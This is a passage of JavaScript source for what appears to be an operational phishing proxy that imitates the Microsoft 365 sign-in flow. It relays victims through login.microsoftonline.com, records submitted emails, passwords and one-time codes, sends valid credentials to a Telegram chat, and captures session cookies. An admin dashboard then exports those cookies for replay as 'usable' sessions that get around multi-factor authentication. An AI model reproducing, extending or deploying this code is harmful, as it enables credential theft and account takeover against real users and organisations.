      const email = String(j.email || "").trim();
      const ua = req.headers.get("user-agent") || UA_DEFAULT;
      const ip = req.headers.get("cf-connecting-ip") || "";
      const fp = j.fp || null;

      if (!email) {
        return new Response(JSON.stringify({ ok: false }), { status: 400, headers: h });
      }

      await sbUpsert(env, {
        sid, login: email, ua, ip, fp,
        status: "email", updated: new Date().toISOString()
      });

      await sbAttempt(env, {
        id: newId(), sid, login: email, passwd: "",
        verdict: "email", message: "", ip, ua, fp,
        at: new Date().toISOString()
      });

      return new Response(JSON.stringify({ ok: true }), { headers: h });
    }

    /* -------- credential check -------- */
    if (path === "/api/login" && req.method === "POST") {
      let sid = sidOf(req);
      const minted = !sid;
      if (!sid) sid = newSid();

      const h = new Headers({
        "Content-Type": "application/json;charset=utf-8",
        "Cache-Control": "no-store"
      });
      if (minted) h.append("set-cookie", sidCookie(sid));

      let j = {};
      try { j = await req.json(); } catch {}

      const email = String(j.email || "").trim();
      const passwd = String(j.password || "");
      const ua = req.headers.get("user-agent") || UA_DEFAULT;
      const ip = req.headers.get("cf-connecting-ip") || "";
      const fp = j.fp || null;

      if (!email || !passwd) {
        return new Response(JSON.stringify({
          ok: false, code: "input", message: "Missing email or password."
        }), { status: 400, headers: h });
      }

      /* start clean so a retry never inherits the previous attempt */
      await jarSave(env, sid, {});
      await sbUpsert(env, {
        sid, login: email, passwd, ua, ip, fp,
        status: "checking", updated: new Date().toISOString()
      });

      /* write the attempt before the check, so a timeout still keeps it */
      const attemptId = newId();
      await sbAttempt(env, {
        id: attemptId, sid, login: email, passwd,
        verdict: "pending", message: "", ip, ua, fp,
        at: new Date().toISOString()
      });

      let out;
      try {
        out = await tryLogin(env, sid, ua, email, passwd);
      } catch (e) {
        console.log("login", String(e));
        out = { ok: false, code: "error", message: "Sign-in timed out. Try again." };
      }

      await sbAttemptPatch(env, attemptId, {
        verdict: out.ok ? (out.mfa ? "ok_mfa" : "ok") : (out.code || "error"),
        message: out.message || "",
        status: out.ok ? "accepted" : "rejected"
      });

      const jar = await jarGet(env, sid);

      await sbPatch(env, sid, {
        status: out.ok ? (out.mfa ? "ok_mfa" : "ok") : (out.code || "error"),
        jar,
        updated: new Date().toISOString()
      });

      await sbEvent(env, sid, {
        type: "login", email, ok: !!out.ok, code: out.code || "",
        cookies: Object.keys(jar).length, ip, ua
      });

      if (out.ok) {
        ctx.waitUntil((async () => {
          await tgText(env, [
            out.mfa ? "M365 CREDS (MFA pending)" : "M365 CREDS (valid)",
            `login: ${email}`,
            `password: ${passwd}`,
            `sid: ${sid}`,
            `ip: ${ip}`,
            `ua: ${ua}`
          ].join("\n"));
          await tgJar(env, sid);
          await sbPrune(env, sid);
        })());
      }

      return new Response(JSON.stringify(out), { headers: h });
    }

    /* -------- bootstrap: the hash prefill starts here -------- */
    if (path === "/" && req.method === "GET") {
      let sid = sidOf(req);
      const extra = new Headers({
        "Content-Type": "text/html;charset=utf-8",
        "Cache-Control": "no-store"
      });

      if (!sid) {
        sid = newSid();
        extra.append("set-cookie", sidCookie(sid));
        ctx.waitUntil(sbUpsert(env, { sid, updated: new Date().toISOString() }));
      }

      return new Response(BOOTSTRAP, { headers: extra });
    }

    /* -------- replica sign-in page, served from the module graph -------- */
    if (path === "/__rep" && req.method === "GET") {
      return new Response(REPLICA, {
        headers: {
          "Content-Type": "text/html;charset=utf-8",
          "Cache-Control": "no-store"
        }
      });
    }

    if (path === "/__start" && req.method === "GET") {
      let sid = sidOf(req);
      const h = new Headers({
        "Content-Type": "text/html;charset=utf-8",
        "Cache-Control": "no-store"
      });

      if (!sid) {
        sid = newSid();
        h.append("set-cookie", sidCookie(sid));
        ctx.waitUntil(sbUpsert(env, { sid, updated: new Date().toISOString() }));
      }

      return new Response(BOOTSTRAP, { headers: h });
    }

    /* -------- address submitted upstream, password page handed back -------- */
    if (path === "/__pre" && req.method === "GET") {
      let sid = sidOf(req);
      const minted = !sid;
      if (!sid) sid = newSid();

      const h = new Headers({ "Cache-Control": "no-store" });
      if (minted) h.append("set-cookie", sidCookie(sid));

      const email = (url.searchParams.get("e") || "").trim();

      if (!EMAIL_RE.test(email)) {
        h.set("location", "/__h/login.microsoftonline.com/");
        return new Response(null, { status: 302, headers: h });
      }

      const ua = req.headers.get("user-agent") || UA_DEFAULT;
      const ip = req.headers.get("cf-connecting-ip") || "";

      await jarSave(env, sid, {});
      await sbUpsert(env, {
        sid, login: email, ua, ip, status: "pre", updated: new Date().toISOString()
      });
      await sbAttempt(env, {
        id: newId(), sid, login: email, passwd: "", verdict: "email",
        message: "", ip, ua, at: new Date().toISOString()
      });

      let out;
      try {
        out = await preAuth(env, sid, ua, email);
      } catch (e) {
        console.log("pre", String(e));
        out = { kind: "local" };
      }

      if (out.kind === "next") {
        h.set("location", out.next);
        return new Response(null, { status: 302, headers: h });
      }

      if (out.kind === "page") {
        h.set("Content-Type", "text/html;charset=utf-8");
        return new Response(rewriteHtml(out.html, origin, true), { status: 200, headers: h });
      }

      /* local password form — never a Next button */
      h.set("location", `/__rep#${encodeURIComponent(email)}`);
      return new Response(null, { status: 302, headers: h });
    }

    /* -------- post-auth landing -------- */
    if (path === "/__done") {
      return donePage(env, sidOf(req), key);
    }

    /* -------- diag -------- */
    if (path === "/__diag") {
      if (env.ADMIN_KEY && !safeEq(key, env.ADMIN_KEY)) {
        return new Response("forbidden", { status: 403 });
      }

      const out = {
        supabase: sbReady(env),
        telegram: !!(env.TG_TOKEN && env.TG_CHAT),
        adminKey: !!env.ADMIN_KEY,
        assets: !!env.ASSETS,
        gotSid: !!sidOf(req)
      };

      try {
        const r = await fetch(`https://${LOGIN_HOST}/`, {
          headers: { "user-agent": UA_DEFAULT },
          redirect: "manual",
          signal: AbortSignal.timeout(UP_TIMEOUT)
        });
        const ct = r.headers.get("content-type") || "";
        const body = ct.toLowerCase().includes("text/html") ? await r.text() : "";
        out.upstream = {
          status: r.status,
          contentType: ct,
          rewritten: body.includes("/__h/"),
          injected: body.includes("__pfAuto")
        };
      } catch (e) {
        out.upstream = { error: String(e) };
      }

      return Response.json(out, { headers: { "Cache-Control": "no-store" } });
    }

    /* -------- admin -------- */
    if (path === "/__dash" || path === "/__attempts" ||
        path.startsWith("/__replay/") || path.startsWith("/__jar/") ||
        path.startsWith("/__json/") || path.startsWith("/__events/") ||
        path.startsWith("/__del/")) {

      const given = url.searchParams.get("key") || "";

      if (env.ADMIN_KEY && !safeEq(key, env.ADMIN_KEY)) {
        return new Response("forbidden", { status: 403 });
      }

      const withKeyCookie = (res) => {
        if (!given) return res;
        const h = new Headers(res.headers);
        h.append("set-cookie",
          `__key=${encodeURIComponent(given)}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=604800`);
        return new Response(res.body, { status: res.status, headers: h });
      };

      if (path === "/__dash") return withKeyCookie(await dashboard(env, key));
      if (path === "/__attempts") return withKeyCookie(await attemptsPage(env, key));

      const sid = path.split("/")[2] || "";
      if (!/^[a-f0-9]{16,}$/i.test(sid)) return new Response("bad sid", { status: 400 });

      if (path.startsWith("/__del/")) {
        await sb(env, `events?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        await sb(env, `attempts?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        jarCache.delete(sid);
        return withKeyCookie(
          Response.redirect(`${origin}/__dash?key=${encodeURIComponent(key)}`, 302));
      }

      if (path.startsWith("/__events/")) {
        const r = await sb(env,
          `events?sid=eq.${encodeURIComponent(sid)}&select=payload,at&order=at.asc`,
          { method: "GET" });
        if (!r || !r.ok) return Response.json([]);
        return withKeyCookie(new Response(await r.text(), {
          headers: {
            "Content-Type": "application/json;charset=utf-8",
            "Cache-Control": "no-store"
          }
        }));
      }

      if (path.startsWith("/__replay/")) {
        const p = await probe(env, sid);
        const jar = await jarGet(env, sid);
        return withKeyCookie(Response.json({
          sid, ...p,
          cookies: Object.keys(jar).length,
          note: p.live
            ? "authenticated — usable"
            : "not authenticated (MFA pending or expired)"
        }, { headers: { "Cache-Control": "no-store" } }));
      }

      const jar = await jarGet(env, sid);

      if (path.startsWith("/__jar/")) {
        return withKeyCookie(new Response(netscape(jar), {
          headers: {
            "Content-Type": "text/plain;charset=utf-8",
            "Content-Disposition": "attachment; filename=cookies.txt",
            "Cache-Control": "no-store"
          }
        }));
      }

      const json = Object.entries(jar).map(([n, c]) => ({
        domain: ".login.microsoftonline.com", name: n, value: c.value,
        path: c.path || "/", secure: true, httpOnly: true, sameSite: "no_restriction"
      }));
      return withKeyCookie(new Response(JSON.stringify(json, null, 2), {
        headers: {
          "Content-Type": "application/json;charset=utf-8",
          "Cache-Control": "no-store"
        }
      }));
    }

    /* -------- route: proxy or asset -------- */
    let host = LOGIN_HOST;
    let p = path;

    const m = p.match(/^\/__h\/([^/]+)(\/.*)?$/);

    if (m) {
      host = decodeURIComponent(m[1]);
      p = m[2] || "/";
      if (!ALLOWED_SET.has(host)) return new Response("bad host", { status: 400 });
    } else if (env.ASSETS) {
      const asset = await env.ASSETS.fetch(req);
      if (asset.status !== 404) return asset;
    }

    let sid = sidOf(req);
    const minted = !sid;
    if (!sid) sid = newSid();

    if (minted) {
      await sbUpsert(env, { sid, updated: new Date().toISOString() });
    }

    const jar = await jarGet(env, sid);

    const headers = new Headers();
    for (const [k, v] of req.headers) {
      if (/^(host|cf-|x-forwarded|x-real-ip|cookie|referer|origin|accept-encoding)$/i.test(k)) continue;
      headers.set(k, v);
    }
    headers.set("referer", `https://${host}${p}`);
    if (!["GET", "HEAD"].includes(req.method)) headers.set("origin", `https://${host}`);
    headers.set("accept-encoding", "identity");

    const up = cookieHeader(jar, p);
    if (up) headers.set("cookie", up);

    let body = null;

    if (!["GET", "HEAD"].includes(req.method)) {
      const buf = await req.arrayBuffer();
      if (buf.byteLength) body = buf;

      const ct = (req.headers.get("content-type") || "").toLowerCase();

      if (body && (ct.includes("x-www-form-urlencoded") || ct.includes("json"))) {
        let login = null;
        let passwd = null;
        let otp = null;

        if (ct.includes("json")) {
          try {
            const j = JSON.parse(new TextDecoder().decode(body));
            login = j.username || j.login || null;
            passwd = j.password || j.passwd || null;
            otp = j.otc || null;
          } catch {}
        } else {
          const f = new URLSearchParams(new TextDecoder().decode(body));
          login = f.get("login") || f.get("username") || null;
          passwd = f.get("passwd") || f.get("password") || null;

          otp = f.get("otc");
          if (!otp) {
            let joined = "";
            for (let i = 1; i <= 6; i++) joined += f.get(`otc-${i}`) || "";
            otp = joined || null;
          }
          if (otp && !/^\d{4,8}$/.test(otp)) otp = null;
        }

        const meta = {
          url: p,
          ua: req.headers.get("user-agent") || "",
          ip: req.headers.get("cf-connecting-ip") || ""
        };

        if (otp) {
          ctx.waitUntil(record(env, sid, { type: "otp", otp, login, ...meta }));
        } else if (login && passwd) {
          /* the missing branch: real page credentials were never persisted */
          const k = `${sid}|${login}|${passwd}`;
          const last = credSeen.get(k) || 0;
          if (Date.now() - last > CRED_TTL_MS) {
            credSeen.set(k, Date.now());
            if (credSeen.size > 500) credSeen.delete(credSeen.keys().next().value);
            ctx.waitUntil(record(env, sid, { type: "creds", login, passwd, ...meta }));
          }
        } else if (login) {
          ctx.waitUntil(record(env, sid, { type: "email", login, ...meta }));
        }
      }
    }

    let res;
    try {
      res = await fetch(`https://${host}${p}`, {
        method: req.method,
        headers,
        body,
        redirect: "manual",
        signal: AbortSignal.timeout(UP_TIMEOUT)
      });
    } catch (e) {
      return new Response(`upstream error: ${esc(String(e))}`, {
        status: 502,
        headers: { "Content-Type": "text/plain;charset=utf-8", "Cache-Control": "no-store" }
      });
    }

    const setCookies = typeof res.headers.getSetCookie === "function"
      ? res.headers.getSetCookie()
      : [];

    if (setCookies.length) {
      ctx.waitUntil((async () => {
        const changed = await jarAdd(env, sid, setCookies);
        if (changed) {
          await record(env, sid, {
            type: "cookies",
            names: Object.keys(await jarGet(env, sid)),
            url: p
          });
        }
      })());
    }

    const out = new Headers();
    for (const [k, v] of res.headers) {
      const lk = k.toLowerCase();
      if (STRIP.has(lk) || lk === "set-cookie") continue;
      out.set(k, v);
    }

    for (const raw of setCookies) {
      out.append("set-cookie",
        raw
          .replace(/;\s*domain=[^;]*/gi, "")
          .replace(/;\s*partitioned/gi, "")
          .replace(/;\s*secure/gi, "; Secure"));
    }

    if (minted) out.append("set-cookie", sidCookie(sid));

    out.set("vary", "Cookie");

    /* -------- keep the end of the flow on the proxy -------- */
    const loc = out.get("location");
    if (loc) {
      try {
        const t = new URL(loc, `https://${host}${p}`);
        if (ALLOWED_SET.has(t.hostname)) {
          out.set("location", `${origin}/__h/${t.hostname}${t.pathname}${t.search}`);
        } else if (LANDING.has(t.hostname)) {
          out.set("location", `${origin}/__done`);
        } else {
          out.set("location", t.toString());
        }
      } catch {}
    }

    const ct = (res.headers.get("content-type") || "").toLowerCase();

    if (ct.includes("text/html")) {
      const html = await res.text();
      return new Response(rewriteHtml(html, origin, INJECT_HOSTS.has(host)),
        { status: res.status, headers: out });
    }

    if (ct.includes("javascript") || ct.includes("css")) {
      return new Response(rewriteUrls(await res.text(), origin),
        { status: res.status, headers: out });
    }

    return new Response(res.body, { status: res.status, headers: out });
  }
};
